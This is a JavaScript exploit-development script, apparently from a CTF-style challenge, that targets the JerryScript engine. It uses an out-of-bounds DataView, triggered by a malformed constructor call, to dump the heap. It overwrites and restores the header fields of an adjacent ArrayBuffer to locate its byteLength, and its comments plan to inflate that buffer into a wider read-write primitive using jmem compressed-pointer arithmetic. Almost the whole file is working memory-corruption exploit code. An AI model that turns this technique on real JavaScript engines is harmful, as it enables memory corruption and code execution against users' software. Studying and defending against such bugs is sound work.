// === DIAGNOSTIC 6: Compare 3 different ab2 sizes to find byteLength field ===
// 
// Strategy: Run with SIZE=8, SIZE=0x100, SIZE=0x1337
// The ONLY field that changes across runs = byteLength.
// Pass SIZE as environment variable... but jerry has no env access.
// So: we embed all 3 tests in one script using FUNCTIONS 
// to force sequential heap allocations.
//
// IMPORTANT: `once` flag = we can only trigger OOB ONCE per process!
// Solution: trigger OOB, use it to probe all 3 sizes via re-allocation.
// Actually: trigger once, use bigdv to inspect freshly allocated objects.

// === PHASE 1: Determine the exact heap offset layout ===

// Step A: Allocate ab1 first, then ab2 with KNOWN size
var ab1 = new ArrayBuffer(32);
var ab2_small = new ArrayBuffer(8);    // byteLength=8=0x08

var oob = new DataView(ab1, 0, 32, null);  // triggered, byteLength=48

print("[*] === RUN: ab2=ArrayBuffer(8) ===");
print("[*] oob.byteLength = " + oob.byteLength);
print("[*] ab2_small.byteLength = " + ab2_small.byteLength);  // confirm=8

print("\n[*] OOB scan (ab2_small header at [32..47]):");
for (var off = 32; off <= 44; off += 4) {
    var v = oob.getUint32(off, true);
    print("  oob[" + off + "] = 0x" + ("00000000"+v.toString(16)).slice(-8)
          + (v === 8 ? "   ← BYTELENGTH=8 FOUND!" : ""));
}

// === PHASE 2: Since we can't re-trigger, allocate MORE objects and scan ===
// Create 3 more ArrayBuffers with distinct sizes right now
// Then SCAN bigdv (after inflation) to find where their byteLength is stored

// First: try to find byteLength in oob for ab2_small
var bl_offset = -1;
for (var off = 32; off <= 44; off += 4) {
    if (oob.getUint32(off, true) === 8) {
        bl_offset = off;
        print("\n[+] byteLength found at oob[" + off + "]!");
        break;
    }
}

if (bl_offset === -1) {
    // byteLength NOT directly visible - it might be stored as jmem offset
    // Try to do corruption probe (careful - will crash if wrong field)
    print("\n[!] byteLength=8 not in oob[32..48]. Doing safe probe...");
    print("    Fields we see:");
    for (var off = 32; off <= 44; off += 4) {
        var v = oob.getUint32(off, true);
        print("    oob[" + off + "] = " + v + " (0x" + v.toString(16) + ")");
    }
    
    // Probe each field:
    // If corrupting it changes ab2_small.byteLength → it's the field
    print("\n[*] Corruption probe (restoring after each):");
    for (var probe_off = 32; probe_off <= 44; probe_off += 4) {
        var orig = oob.getUint32(probe_off, true);
        var before = ab2_small.byteLength;
        
        // Write a distinctive value
        oob.setUint32(probe_off, 0x0000CAFE, true);
        
        var after = -1;
        try { after = ab2_small.byteLength; } catch(e) { after = -999; }
        
        // Restore
        oob.setUint32(probe_off, orig, true);
        
        print("  probe oob[" + probe_off + "]: orig=0x" + orig.toString(16)
              + " → byteLen: " + before + " → " + after
              + (after !== before ? "  *** CHANGED! ***" : ""));
    }
    
    // === EXTRA: Try to figure out jmem compressed pointer ===
    // If data is stored via compressed ptr:
    // For ab2_small=ArrayBuffer(8), data cp = addr_of_data >> 3 >> 3 = addr/64
    // addr of ab2_small.data ≈ addr of ab1 + 48 + 16 = ab1_data + 32 + 16 = ?
    // jmem_base is at some static address; compressed ptr = (ptr - jmem_base) / 8
    // 
    // If ab1 starts at jmem_base + K:
    //   ab1.data = jmem_base + K + 16
    //   ab2.header = jmem_base + K + 48  
    //   ab2.data = jmem_base + K + 48 + 16 = jmem_base + K + 64
    //   compressed ptr = (K + 64) / 8
    //
    // We can VERIFY this! Write known value to ab2_small.data[0],
    // then scan oob for a value that, when treated as cp, maps to that location.
    
    var dv_small = new DataView(ab2_small);
    dv_small.setUint32(0, 0xABCD1234, true);
    
    print("\n[*] ab2_small.data[0] set to 0xABCD1234");
    print("[*] Looking for compressed pointer in oob that points to this value...");
    
    // The actual data of ab2_small is somewhere in jmem.
    // Try reading jmem at (oob[probe_off] << 3) relative to start of our view... 
    // We need bigdv for this. Let's try to inflate ab2_small.
    
    print("\n[!] Cannot inflate without knowing byteLength field offset.");
    print("    Will try BYTE-LEVEL scan for 0x08 (byteLength) in entire oob:");
    for (var boff = 32; boff < 48; boff++) {
        var bv = oob.getUint8(boff);
        if (bv === 8) print("  BYTE oob[" + boff + "] = 8  ← possible byteLength byte");
    }
    
    print("\n[*] Full byte dump oob[32..47]:");
    var line = "  ";
    for (var boff = 32; boff < 48; boff++) {
        var bv = oob.getUint8(boff);
        line += ("0"+bv.toString(16)).slice(-2) + " ";
    }
    print(line);
}